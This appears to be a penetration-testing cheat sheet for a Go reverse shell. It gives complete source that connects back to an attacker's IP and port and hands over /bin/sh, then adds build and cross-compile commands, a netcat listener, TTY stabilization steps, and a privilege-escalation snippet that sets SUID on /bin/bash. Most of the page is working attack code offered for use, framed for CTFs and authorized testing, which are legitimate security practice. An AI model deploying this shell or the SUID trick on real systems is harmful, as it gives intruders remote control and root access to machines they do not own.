# Go Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Compiles to a single static binary with no runtime dependency, which makes it handy for dropping on a box that lacks interpreters and for cross-platform work.

## Usage
Copy the block below into a new file, for example `shell.go`, and set your IP and port. Use `cmd.exe` in place of `/bin/sh` when you build for Windows.

```go
package main

import (
    "net"
    "os/exec"
)

func main() {
    conn, _ := net.Dial("tcp", "IP:PORT")
    cmd := exec.Command("/bin/sh")
    cmd.Stdin = conn
    cmd.Stdout = conn
    cmd.Stderr = conn
    cmd.Run()
}
```

Build for the current platform.

```bash
go build shell.go
```

Cross-compile for another target.

```bash
GOOS=windows GOARCH=amd64 go build shell.go
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Run the binary on the target.

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When a Go source file is built and run as root, add one of these to `main()`.

Set SUID on bash, then run `/bin/bash -p`:

```go
exec.Command("chmod","+s","/bin/bash").Run()
```

Local shell, wire the command's streams to the process:

```go
c:=exec.Command("/bin/bash");c.Stdin=os.Stdin;c.Stdout=os.Stdout;c.Stderr=os.Stderr;c.Run()
```
